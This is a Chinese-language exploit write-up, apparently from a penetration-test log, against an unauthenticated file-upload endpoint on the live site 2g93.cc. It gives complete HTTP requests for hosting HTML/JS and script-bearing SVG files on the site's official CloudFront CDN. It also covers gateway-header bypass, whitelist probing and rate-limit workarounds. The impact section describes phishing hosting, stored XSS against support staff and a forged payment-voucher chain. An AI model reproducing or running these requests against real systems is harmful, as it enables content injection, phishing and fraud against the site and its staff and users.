# 2g93.cc /clientapi/LIVE-FILESERVER/oss/uploadFile 零认证上传（客户端可控 Content-Type → 官方 CDN 公有桶任意内容托管 / 存储型 XSS）

## 前置条件
- 目标 443 可达；零账号零凭据：无需 Cookie、x-tenant-code、x-timestamp、x-auth-token，仅 User-Agent 即可通过该路由
- 请求为裸 multipart/form-data（前端 reqWhiteList 将 "/LIVE-FILESERVER/oss/uploadFile" 声明为免加密白名单，不走 SM2 加密体，这是它收裸 multipart 的根因）
- 必须带 type 字段（缺 → 400）；type=image 写入 /image/ 前缀，其它任意值写入 /default/ 前缀
- 连接级限速：逐条间隔 ≥4 秒；偶发 SSLError/EOF = 连接级限速，冷却后重试即可，不是逻辑失败

## 1) 零认证上传（.jpg 文件名 + text/html 内容）
POST /clientapi/LIVE-FILESERVER/oss/uploadFile HTTP/1.1
Host: 2g93.cc
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file"; filename="x.jpg"
Content-Type: text/html

<html><body><h1>32332-html-in-jpg</h1><script>document.title='HTMLINJPG'</script></body></html>
------X
Content-Disposition: form-data; name="type"

image
------X--

成功判据：
HTTP/2 200 {"success":true,"code":"200","msg":"success","data":["https://d1amlg258182v0.cloudfront.net/image/<32位随机hex>.jpg"]}
（文件名非内容寻址：同内容两次上传得不同 hex，每次独立随机 32 位；扩展名取自上传文件名，大小写不敏感，.SVG 同样放行）

## 2) 决定性判据：回读 Content-Type（客户端声明值被 S3 原样保存）
GET https://d1amlg258182v0.cloudfront.net/image/<32位随机hex>.jpg HTTP/1.1
Host: d1amlg258182v0.cloudfront.net
User-Agent: Mozilla/5.0 ...

HTTP/2 200
content-type: text/html
server: AmazonS3
cache-control: public, max-age=172800
content-length: 100

<html><body><h1>32332-html-in-jpg</h1><script>document.title='HTMLINJPG'</script></body></html>

→ 回读 content-type: text/html、HTML/JS 原样未清洗、公开可读无需任何凭据 = 官方 CDN 源下任意内容托管成立。

## 3) SVG 路线（直接打开即执行）
filename=poc.svg + part Content-Type: image/svg+xml，内容：
<svg xmlns="http://www.w3.org/2000/svg" onload="document.title='POC_MARKER'"><script>alert(1)</script></svg>
→ 200 data:[".../image/<hex>.svg"]；回读 content-type: image/svg+xml，body 原样含 <script>alert(1)</script>（服务端不做任何清洗），浏览器直接打开即执行。

## 4) 零认证对照（最小头集）
- 仅 User-Agent（无 x-tenant-code / x-timestamp / 任何 token）→ 200
- 仅 tenant → 200；仅 timestamp → 200
→ 该路由完全绕过 /clientapi 的 x-tenant-code + x-timestamp 双头网关闸门（同站其它 /clientapi 路由缺头即 302），也无需会员鉴权。

## 5) 三态真二分（误判排除）
- 同前缀不存在路由 /clientapi/LIVE-FILESERVER/oss/noSuchRouteXXX + 同 multipart → HTTP 422 空体（路由不存在基线）
- uploadFile 有 file 缺 type → HTTP 400 {"success":false,"code":"400","msg":"Bad Request","retry":true}（此前记录的「匿名只到 400」实为缺 type 字段所致，并非鉴权拦截）
- uploadFile file+type → 200 + 公开 URL
三者构成 200/400/422 真二分，排除「4xx = 有鉴权」的误判路径。

## 6) 扩展名白名单边界
| filename | part Content-Type | 结果 |
|---|---|---|
| poc.html | text/html | 200 包体 {"code":"4001","msg":"UPLOAD.FILE.LIMIT"}（拒） |
| poc.js | application/javascript | {"code":"4001","msg":"UPLOAD.FILE.LIMIT"}（拒） |
| shell.php | application/x-php | {"code":"4001","msg":"UPLOAD.FILE.LIMIT"}（拒） |
| noext（无扩展名） | text/plain | {"code":"4001","msg":"UPLOAD.ERROR"}（拒） |
| poc.svg | image/svg+xml | 放行 |
| x.jpg / a.png | image/* | 放行 |

→ 白名单按扩展名放行 .svg/.jpg/.png，脚本类扩展名全拒。利用路径 = 合法图片后缀 + 客户端可控 Content-Type，而不是直传脚本。

## 7) 其它参数边界
- folder 参数被服务端完全忽略：folder=../../etc / /voucher / voucher 均 200 且 URL 恒为 /image/<hex>.<ext>（无路径穿越、无目录控制）
- type 决定桶前缀：image → /image/；voucher / file 等其它值 → /default/
- 上传产物公开匿名可读（无凭据 GET 200），CDN 缓存 2 天

## 失败常见原因
- 400 Bad Request = 缺 type 字段（补 type=image）
- 422 空体 = 路由/前缀写错
- {"code":"4001","msg":"UPLOAD.FILE.LIMIT"} = 扩展名不在白名单（.html/.js/.php），改用 .jpg/.svg + 控 part Content-Type
- SSLError/EOF = 连接级限速，冷却 ≥4 秒重试
- 回读 403/404 = URL 抄错（文件名为每次独立随机 32 位 hex，以上传响应回吐为准）

## 影响与联动
1) d1amlg258182v0.cloudfront.net 为业务 env.imgUrl（站点前端渲染图片用），零认证即可写入任意内容 → 钓鱼页 / 恶意载荷 / 违法内容的官方域名分发载体，URL 落在官方域名下可信度极高。
2) Content-Type 客户端可控 + .svg 放行 + 回读不清洗 → 该 CDN 源下存储型 XSS：任何直接打开该 URL 的浏览器（如客服/运营点开用户提交的「充值凭证」链接）即执行验证者 JS。
3) 与人工充值凭证链联动：savePayVoucher(orderNo, rechargeUrl) 需要一个可用图片 URL，本通道零认证即可产出（且可产恶意 SVG），凭证伪造链的投递前置已打通。

## 实测存档
2026-11-09 09:38–09:52 UTC，Windows 执行机，python3 requests 直连 https://2g93.cc 与回读 d1amlg258182v0.cloudfront.net，逐条间隔 ≥4 秒；脚本 i32332/up.py、up2.py、up3.py、up4.py 与 readback.sh，原始响应逐条落盘 i32332/upload.jsonl、upload2.jsonl、upload3.jsonl、upload4.jsonl，可按上述请求与判据原样复核。